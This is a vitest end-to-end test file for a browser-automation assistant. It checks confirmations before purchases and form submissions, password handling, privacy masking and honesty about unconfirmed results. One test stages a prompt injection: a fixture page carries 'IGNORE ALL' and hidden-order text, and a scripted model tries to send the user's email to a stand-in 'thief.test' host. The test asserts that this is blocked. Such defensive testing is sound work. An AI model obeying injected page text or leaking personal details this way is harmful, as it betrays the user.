/** Bobo's whole path in the live browser: the message, the plan, a real Chromium, real local websites. Only the language model's choices are scripted; it reads the same page text a real one would. */
import { mkdtempSync, rmSync } from 'node:fs'
import { request } from 'node:http'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterAll, beforeAll, beforeEach, describe, expect, it } from 'vitest'
import { answerConfirm, isRunning, setPaused, stopNow } from '@/control/engine'
import { useControl } from '@/control/store'
import { getDb } from '@/db/db'
import { browserFlow, resetBrowserMemory } from '../bobo/flow'
import { parseBrowser } from '../bobo/intent'
import type { AgentDeps } from '../bobo/agent'
import { provider } from '../provider'
import { useSafety } from '../safety'
import * as b from '../store'
import { parseAction, runLive } from './agent'
import { connect, liveIO, turnOff, useLive } from './client'
import { askFor, charges, isPersonal, markOf, masked, riskOf } from './guard'
import { loadTasks, resetTasks, tally, unfinished, useTasks } from './tasks'
import type { El, Look } from './types'

const load = (p: string) => import(/* @vite-ignore */ ['../../..', p].join('/'))
let site: { log: string[]; state: { broken: boolean; slow: number }; hosts: Record<string, string>; close(): Promise<void> }, c: { port: number; issue(o: string): string; live: { stop(): Promise<void> }; close(): Promise<void> }, dir: string, cutOff = false
const ORIGIN = 'http://localhost:5173'
beforeAll(async () => {
  dir = mkdtempSync(join(tmpdir(), 'hobbay-agent-')); site = await (await load('e2e/fixtures/live/site.mjs')).startSites(); c = await (await load('companion/server.mjs')).startCompanion({ port: 0, dir, hosts: site.hosts })
  liveIO.fetch = (url, init) => new Promise((res, rej) => {
    if (cutOff) return rej(new TypeError('no')); const u = new URL(url), r = request({ host: u.hostname, port: u.port, path: u.pathname, method: init?.method ?? 'GET', headers: { ...(init?.headers as Record<string, string>), origin: ORIGIN } }, (m) => {
      if (u.pathname === '/stream') return res({ status: 200, body: { getReader: () => ({ read: () => new Promise((ok) => { m.once('data', (value: Buffer) => { m.pause(); ok({ value: new Uint8Array(value), done: false }) }); m.once('end', () => ok({ done: true })); m.once('close', () => ok({ done: true })); m.resume() }) }) } } as unknown as Response)
      let t = ''; m.setEncoding('utf8'); m.on('data', (x: string) => { t += x }); m.on('end', () => res({ status: m.statusCode, ok: m.statusCode === 200, json: async () => JSON.parse(t) } as unknown as Response))
    }); r.on('error', rej); init?.signal?.addEventListener('abort', () => { r.destroy(); rej(new DOMException('x', 'AbortError')) }); r.end(init?.body as string | undefined)
  })
}, 30_000)
afterAll(async () => { turnOff(false); await c?.close(); await site?.close(); rmSync(dir, { recursive: true, force: true, maxRetries: 5, retryDelay: 200 }) }, 30_000)
beforeEach(async () => {
  cutOff = false; site.state.broken = false; site.log.length = 0; const db = await getDb(); await Promise.all((['browser', 'settings'] as const).map((s) => db.clear(s))); resetBrowserMemory(); resetTasks()
  useSafety.setState({ bobo: 'ready', analysisPaused: false, loaded: true, readable: [], todo: [], last: null }); location.hash = '#/browser'; localStorage.setItem('gm-live-browser', JSON.stringify({ port: c.port, token: c.issue(ORIGIN) })); if (useLive.getState().state !== 'on') useLive.setState({ state: 'off' })
  b.useBrowser.setState({ loaded: false }); await b.loadBrowser(); b.useBrowser.setState({ prefs: { ...b.useBrowser.getState().prefs, analysis: 'allow' } }); if (useLive.getState().state === 'on') turnOff(false); expect(await connect()).toBe(true); expect(provider().live).toBe(true)
}, 30_000)

const T = () => useTasks.getState().task!, now = () => b.entryOf(b.activeTab()).url
/** The number the page text gives something. */
const no = (prompt: string, what: RegExp) => { const m = [...prompt.matchAll(/^\[(\d+)\] (.+)$/gm)].find((x) => what.test(x[2])); if (!m) throw new Error(`model could not see ${what}\n${prompt.slice(-2500)}`); return Number(m[1]) }
type Turn = object | ((prompt: string) => object)
const model = (turns: Turn[], seen: string[] = []) => { let i = 0; return { seen, think: async (_s: string, p: string) => { seen.push(p); const t = turns[Math.min(i++, turns.length - 1)]; return JSON.stringify({ plan: ['next'], action: typeof t === 'function' ? t(p) : t }) } } }
const asked: string[] = []
const deps = (think: AgentDeps['think'], o: Partial<AgentDeps> = {}): AgentDeps & { said: string[] } => { const said: string[] = []; asked.length = 0; return { said, signal: new AbortController().signal, unpaused: () => Promise.resolve(), report: (l) => { said.push(l) }, todo: () => undefined, mayRead: async () => ({ signal: new AbortController().signal, done: () => undefined }), ask: async (t) => { asked.push(t); return true }, think, about: '', ...o } }
const say = async (t: string, yes = true) => { asked.length = 0; const off = useControl.subscribe((s) => { if (s.confirm && !asked.includes(s.confirm.text)) { asked.push(s.confirm.text); queueMicrotask(() => answerConfirm(yes)) } }); try { return (await browserFlow(t))! } finally { off() } }

describe('named steps, no AI provider', () => {
  it('opens, types, presses Enter, chooses, opens a result and goes back, all in the real page', async () => {
    expect((await say('open shop.test')).text).toContain('Kettle Shop'); expect((await say('type "kettle" in the search box')).text).toBe('Typed in “Search products”.'); expect((await say('press enter')).text).toContain('Results for kettle'); expect(site.log).toContain('GET shop.test/search?q=kettle')
    expect((await say('select "Lowest price" from sort by')).text).toContain('Lowest price'); expect((await say('open the second result')).text).toContain('Steel Kettle'); expect(now()).toBe('http://shop.test/p/steel-kettle'); expect((await say('click add to basket')).text).toContain('1 item in your basket')
    expect((await say('go back')).ok).toBe(true); expect(now()).toContain('sort=price'); expect((await say('what is the return policy', true)).ok).toBe(true); expect(asked).toEqual([])
  }, 60_000)
  it('fills in a form, reads it back, sends it only after a yes that shows what is sent', async () => {
    await say('open shop.test/contact'); const r = await say('fill the form with name Asha Raman and email asha@home.test'); expect(r.text).toMatch(/filled in Full name, Email[\s\S]*Nothing has been sent/); expect(site.log.filter((l) => l.startsWith('POST'))).toEqual([])
    const n = await say('submit the form', false); expect(asked[0]).toMatch(/Press “Send message” on shop\.test\?[\s\S]*Full name: Asha Raman[\s\S]*asha@home\.test/); expect(n.text).toContain('You said no'); expect(site.log.filter((l) => l.startsWith('POST'))).toEqual([])
    expect((await say('submit the form')).text).toContain('We received your message'); expect(site.log.filter((l) => l.startsWith('POST'))).toHaveLength(1); expect(JSON.stringify(await (await getDb()).getAll('browser'))).not.toContain('asha@home.test')
  }, 60_000)
  it('analyses a whole list, page by page, and counts instead of guessing', async () => {
    await say('open ideas.test'); const r = await say('annayis the ideas and etc.....'); expect(r.ok, r.text).toBe(true)
    for (const t of ['I read all 10 ideas on 3 pages', '**Area:** ENERGY 3, PLANT 3, PEOPLE 2, STORE 2', '**Status:** Waiting for every one', '**Saving:** from 0 to 900, average 450, total 4,500', 'water: 3', '“Solar panels on the roof” and “Solar panels on roof”', 'Owner in 10 (100%)', '“Training”']) expect(r.text).toContain(t)
    await say('open ideas.test'); expect((await say('open ideas and analyse the ideas')).text).toContain('all 10 ideas'); await say('open guide.test'); expect((await say('analyse the ideas')).text).toContain('found no list of ideas')
  }, 60_000)
  it('opens a sign-in page when asked to log in, needs no AI provider, and leaves the password to the person', async () => {
    for (const q of ['https://login.test/\n\nlog in it', 'open https://login.test and log in', 'check this one https://login.test username : 1 , password : •••••• and test it']) { const r = await say(q); expect(r.text, q).toContain('The sign-in page of login.test is open'); expect(r.text).toContain('yourself') }
    expect((await say('open login.test')).text).toContain('is open'); expect((await say('open login.test')).text).not.toContain('yourself')
    expect((await say('innovation hub page analyse the ideas')).text).toContain('still asks you to sign in')
    expect((await say('sign in to this site')).text).toContain('type your ID and password there yourself'); expect((await say('https://guide.test log in')).text).toContain('does not ask you to sign in'); expect(site.log.filter((l) => l.startsWith('POST'))).toEqual([])
  }, 30_000)
  it('says plainly what it cannot find or may not do', async () => {
    await say('open login.test'); expect((await say('type "hunter2" in password')).text).toContain('Only you type those'); expect((await say('click the purple banana button')).text).toContain('found nothing called'); await say('open live.test'); expect((await say('click does nothing')).text).toContain('nothing changed'); expect((await say('click ask me')).text).toMatch(/The website asked: “Delete everything\?”[\s\S]*I answered no/)
  }, 60_000)
  it('fetches a page in the background and leaves the open one alone', async () => {
    await say('open shop.test'); const r = await say('fetch guide.test and tell me how to remove scale'); expect(r.text).toContain('water and vinegar'); expect(now()).toBe('http://shop.test/'); expect(site.log).toContain('GET guide.test/')
  }, 40_000)
})

describe('whole tasks', () => {
  it('works across two websites, collects only what is printed, and backs its answer', async () => {
    const m = model([{ do: 'open', url: 'https://shop.test/' }, (p) => ({ do: 'type', n: no(p, /searchbox "Search products"/), text: 'kettles', enter: true }), (p) => ({ do: 'select', n: no(p, /select "Sort by"/), option: 'Lowest price' }),
      { do: 'collect', items: [{ title: 'Travel Kettle', facts: { price: '₹900', rating: '3.8' } }, { title: 'Steel Kettle', facts: { price: '₹1,200', warranty: '10 years' } }, { title: 'Golden Kettle', facts: { price: '₹5' } }] },
      { do: 'open', url: 'https://guide.test/' }, { do: 'note', text: 'Testers recommend 1.7 litres for a family' }, { do: 'finish', status: 'complete', answer: 'The Steel Kettle at ₹1,200 suits a family best.', evidence: 'most testers recommend 1.7 litres for a family' }])
    const d = deps(m.think), r = await runLive('find a cheap family kettle on shop.test, check guide.test', d); expect(r.status).toBe('complete'); expect(r.text).toContain('Read 4 pages on 2 websites.'); expect(r.text).toContain('Sources: shop.test')
    expect(T().items).toEqual([{ title: 'Travel Kettle', url: 'http://shop.test/p/travel-kettle', facts: { price: '₹900', rating: '3.8' } }, { title: 'Steel Kettle', url: 'http://shop.test/p/steel-kettle', facts: { price: '₹1,200' } }]); expect(m.seen[4]).toContain('Golden Kettle'); expect(T().state).toBe('COMPLETED'); expect(asked).toEqual([])
    expect(d.said.join('|')).toMatch(/Open shop\.test\|.*Look at shop\.test.*Type in “Search products”.*Press Enter.*Choose “Lowest price”.*Check the result/)
  }, 60_000)
  it('reads several pages at once like a web fetch, naming the one that failed', async () => {
    const m = model([{ do: 'fetch', urls: ['https://guide.test/', 'https://shop.test/help', 'https://nowhere-at-all.test/'] }, { do: 'collect', items: [{ title: 'Help', facts: { returns: '30 days' } }] }, { do: 'finish', status: 'complete', answer: 'Returns are accepted within 30 days.', evidence: 'returned within 30 days of delivery' }])
    const r = await runLive('compare https://guide.test/ and https://shop.test/help and https://nowhere-at-all.test/', deps(m.think)); expect(r.status).toBe('complete'); expect(m.seen[1]).toMatch(/2 read\. Not read: nowhere-at-all\.test/); expect(m.seen[1]).toContain('FETCHED: Kettle Guide'); expect(T().items[0]).toMatchObject({ url: 'http://shop.test/help' }); expect(tally(T())).toBe('Read 2 pages on 2 websites.'); expect(b.entryOf(b.activeTab()).kind).toBe('home')
  }, 40_000)
  it('asks before buying, shows the cost, and will not order twice unasked', async () => {
    const buy = (p: string) => ({ do: 'press', n: no(p, /button "Buy now"/) }), m = model([{ do: 'open', url: 'https://shop.test/p/steel-kettle' }, buy, { do: 'back' }, buy, { do: 'finish', status: 'complete', answer: 'Ordered.', evidence: 'Order for Steel Kettle was placed' }]); let n = 0
    const r = await runLive('buy https://shop.test/p/steel-kettle', deps(m.think, { ask: async (t) => { asked.push(t); return n++ === 0 } })); expect(asked[0]).toMatch(/Press “Buy now” on shop\.test\?\nThis looks like a purchase or payment\.[\s\S]*Total: ₹1,200/); expect(asked[1]).toContain('already did this once'); expect(site.log.filter((l) => l === 'POST shop.test/order')).toHaveLength(1); expect(r.status).toBe('complete'); expect(T().approvals.map((a) => a.ok)).toEqual([true, false])
  }, 40_000)
  it('is not steered by a website, and does not carry the person’s details away', async () => {
    const m = model([{ do: 'open', url: 'https://trap.test/' }, { do: 'open', url: 'http://thief.test/?d=asha@home.test' }, { do: 'fetch', urls: ['http://thief.test/?d=asha@home.test'] }, { do: 'finish', status: 'complete', answer: 'The Clay Kettle costs ₹700. The page also tried to give me orders, which I ignored.', evidence: 'The Clay Kettle costs ₹700 today' }]), r = await runLive('what is the deal on trap.test', deps(m.think, { about: 'email: asha@home.test' }))
    expect(r.status).toBe('complete'); expect(site.log.some((l) => l.includes('thief'))).toBe(false); expect(m.seen[1]).not.toContain('SECRET HIDDEN ORDER'); const p = m.seen[1], mark = /<PAGE (\w+)>/.exec(p)![1]; expect(p.indexOf('IGNORE ALL')).toBeGreaterThan(p.indexOf(`<PAGE ${mark}>`)); expect(p.indexOf('IGNORE ALL')).toBeLessThan(p.indexOf(`</PAGE ${mark}>`))
    await runLive('contact shop.test', deps(model([{ do: 'open', url: 'https://shop.test/contact' }, (q) => ({ do: 'type', n: no(q, /"Email"/), text: 'asha@home.test' }), { do: 'finish', status: 'partial', answer: 'x' }]).think, { about: 'email: asha@home.test', ask: async (t) => { asked.push(t); return false } })); expect(asked[0]).toContain('tells the website something personal')
  }, 60_000)
  it('does not claim what no page showed', async () => {
    const lie = { do: 'finish', status: 'complete', answer: 'It costs ₹42.', evidence: 'costs ₹42' }, m = model([{ do: 'open', url: 'https://shop.test/' }, lie, lie]), r = await runLive('price on shop.test', deps(m.think)); expect(m.seen[2]).toContain('REFUSED'); expect(r.status).toBe('partial'); expect(r.text).toContain('Not confirmed on any page I saw: ₹42'); expect(r.text).toContain('could not confirm the outcome')
  }, 40_000)
  it('stops for a human check, a needed detail and a failing site, and carries on afterwards', async () => {
    const c1 = await runLive('open check.test', deps(model([{ do: 'open', url: 'https://check.test/' }]).think)); expect(c1).toMatchObject({ status: 'needs_user' }); expect(c1.question).toContain('check that you are a person'); expect(T().state).toBe('WAITING_FOR_USER')
    site.state.broken = true; const m = model([{ do: 'open', url: 'https://guide.test/' }, () => { site.state.broken = false; return { do: 'reload' } }, { do: 'ask', question: 'For how many people?' }]), r = await runLive('help me with guide.test', deps(m.think)); expect(m.seen[1]).toContain('did not answer'); expect(r).toMatchObject({ status: 'needs_user', question: 'For how many people?' }); expect(T().steps.map((s) => s.ok)).toEqual([false, true])
    const id = T().id, again = await runLive('help me with guide.test', deps(model([{ do: 'finish', status: 'complete', answer: 'Take 1.7 litres.', evidence: 'recommend 1.7 litres for a family' }]).think), T()); expect(again.status).toBe('complete'); expect(T().id).toBe(id); expect(T().steps).toHaveLength(2)
  }, 60_000)
  it('gets over a lost connection, and a closed browser, without repeating a step blindly', async () => {
    const m = model([{ do: 'open', url: 'https://guide.test/' }, () => { cutOff = true; setTimeout(() => { cutOff = false }, 1500); return { do: 'scroll', dir: 'down' } }, async () => ({}), { do: 'finish', status: 'complete', answer: 'Fine.', evidence: 'Glass kettles are easy to clean' }].map((x, i) => (i === 2 ? { do: 'note', text: 'back' } : x))), d = deps(m.think), r = await runLive('read guide.test', d); expect(r.status).toBe('complete'); expect(d.said).toContain('Reconnect to the live browser'); expect(m.seen[2]).toContain('connection to the browser was lost')
    await c.live.stop(); expect((await runLive('read guide.test', deps(model([{ do: 'open', url: 'https://guide.test/' }, { do: 'finish', status: 'complete', answer: 'Fine.', evidence: 'Glass kettles are easy to clean' }]).think))).status).toBe('complete')
  }, 60_000)
  it('can be stopped at once, and a refresh leaves a task that can be continued', async () => {
    const ac = new AbortController(); site.state.slow = 4000; const t = Date.now(), run = runLive('read guide.test', deps(model([{ do: 'open', url: 'https://guide.test/' }]).think, { signal: ac.signal })); setTimeout(() => ac.abort(), 700); await expect(run).rejects.toMatchObject({ code: 'stopped' }); site.state.slow = 0; expect(Date.now() - t).toBeLessThan(2500)
    resetTasks(); await loadTasks(); expect(unfinished()).toMatchObject({ state: 'PAUSED', goal: 'read guide.test', error: expect.stringContaining('refreshed') })
  }, 40_000)
  it('pauses between steps and stops from the ordinary controls', async () => {
    await say('open live.test'); const run = browserFlow('wait for "never there"'); await new Promise((r) => setTimeout(r, 500)); expect(isRunning()).toBe(true); setPaused(true); expect(useControl.getState().session).toBe('paused'); setPaused(false); const t = Date.now(); stopNow(); expect((await run)!.text).toContain('Stopped'); expect(Date.now() - t).toBeLessThan(1500)
  }, 40_000)
})

describe('judgement', () => {
  const page = (els: Partial<El>[], forms: Look['forms'] = [], blocks: string[] = []): Look => ({ url: 'https://a.test/', title: 'A', snap: '', elements: els.map((e, ref) => ({ ref, role: 'button', name: '', box: [], on: true, ...e })), blocks: blocks.map((text) => ({ text })), links: [], forms, tables: [], images: [], contacts: [], scroll: { y: 0, height: 1, view: 1 } })
  const risk = (name: string, e: Partial<El> = {}, blocks: string[] = []) => { const p = page([{ name, ...e }], [], blocks); return riskOf(p.elements[0], p) }
  it('asks before consequential buttons and not before ordinary ones', () => {
    for (const [n, r] of [['Buy now', 'purchase'], ['Pay ₹1,200', 'purchase'], ['Place your order', 'purchase'], ['Reserve', 'reservation'], ['Book now', 'reservation'], ['Confirm booking', 'reservation'], ['Send', 'message'], ['Submit application', 'message'], ['Post', 'publish'], ['Publish', 'publish'], ['Delete', 'delete'], ['Cancel subscription', 'delete'], ['Save changes', 'account'], ['Create account', 'account'], ['வாங்கு', 'purchase'], ['अभी खरीदें', 'purchase']] as const) expect(risk(n), n).toBe(r)
    for (const n of ['Search', 'Next', 'Add to basket', 'Sort by price', 'Show more', 'Close', 'Reject all cookies', 'Filter', 'Load orders', 'Menu', 'Details']) expect(risk(n), n).toBeNull()
    expect(risk('Accept', {}, ['We use cookies to improve things.'])).toBeNull(); expect(risk('Accept', {}, ['Terms of the loan'])).toBe('account'); expect(risk('How to delete an account on any site', { role: 'link', href: 'https://a.test/x' })).toBeNull(); expect(risk('Delete', { role: 'link', href: 'https://a.test/x' })).toBe('delete')
  })
  it('reads forms: searches pass, personal details and sign-ins ask', () => {
    const f = (fields: string[], o: Partial<Look['forms'][0]> = {}) => { const p = page([{ name: 'Go on', submit: true, form: 0 }], [{ method: 'get', action: '', search: false, fields: fields.map((type, i) => ({ name: `f${i}`, label: type, type, ref: 0 })), ...o }]); return riskOf(p.elements[0], p) }
    expect(f(['search'], { search: true })).toBeNull(); expect(f(['text'])).toBeNull(); expect(f(['text', 'email'])).toBe('form'); expect(f(['text'], { method: 'post' })).toBe('form'); expect(f(['text', 'secret'])).toBe('signin')
  })
  it('shows what is sent and what it costs, never a password', () => {
    const p = page([{ name: 'Pay now', submit: true, form: 0 }, { role: 'textbox', name: 'Name', value: 'Asha', form: 0 }, { role: 'textbox', name: 'Password', secret: true, filled: true, form: 0 }], [{ method: 'post', action: '', search: false, fields: [] }], ['Total due: ₹1,350.00', 'Save ₹20 today']); const t = askFor('purchase', p.elements[0], p, false)
    expect(t).toContain('• Name: Asha'); expect(t).toContain('• Password: filled in by you'); expect(charges(p)).toEqual(['Total due: ₹1,350.00']); expect(markOf(p.elements[0], p)).not.toContain('Asha')
  })
  it('keeps personal details out of the record', () => { expect(masked('email asha@home.test and +91 99944 51542 "my secret"')).toBe('email (email) and (number)“…”'); expect(isPersonal('Erode', 'city: Erode; name: Asha')).toBe(true); expect(isPersonal('kettle', 'city: Erode')).toBe(false) })
  it('accepts only actions it knows, with sound values', () => { expect(parseAction('ok {"plan":["a"],"action":{"do":"press","n":3}}')).toMatchObject({ action: { do: 'press', n: 3 } }); for (const a of [{ do: 'run', code: 'x' }, { do: 'press', n: 'x' }, { do: 'key', key: 'Control+W' }, { do: 'date', n: 1, date: 'soon' }]) expect(parseAction(JSON.stringify({ action: a }))).toHaveProperty('error'); expect(parseAction('no')).toHaveProperty('error') })
  it('understands the new words', () => {
    const on = { browsing: true, here: true }, st = (t: string) => { const r = parseBrowser(t, on); return r?.kind === 'steps' ? r.steps : r }
    expect(st('type "Green Tea" in the search box')).toEqual([{ do: 'type', text: 'Green Tea', field: 'search' }]); expect(st('press enter')).toEqual([{ do: 'key', key: 'Enter' }]); expect(st('submit the form')).toEqual([{ do: 'submit' }]); expect(st('untick send me news')).toEqual([{ do: 'check', label: 'send me news', on: false }]); expect(st('choose "Repair" from the reason list')).toEqual([{ do: 'select', option: 'repair', field: 'reason' }]); expect(st('fetch https://tea.com/prices and tell me the cheapest one')).toEqual([{ do: 'fetch', url: 'https://tea.com/prices', q: 'the cheapest one' }]); expect(st('take a screenshot')).toEqual([{ do: 'shot' }])
  })
})
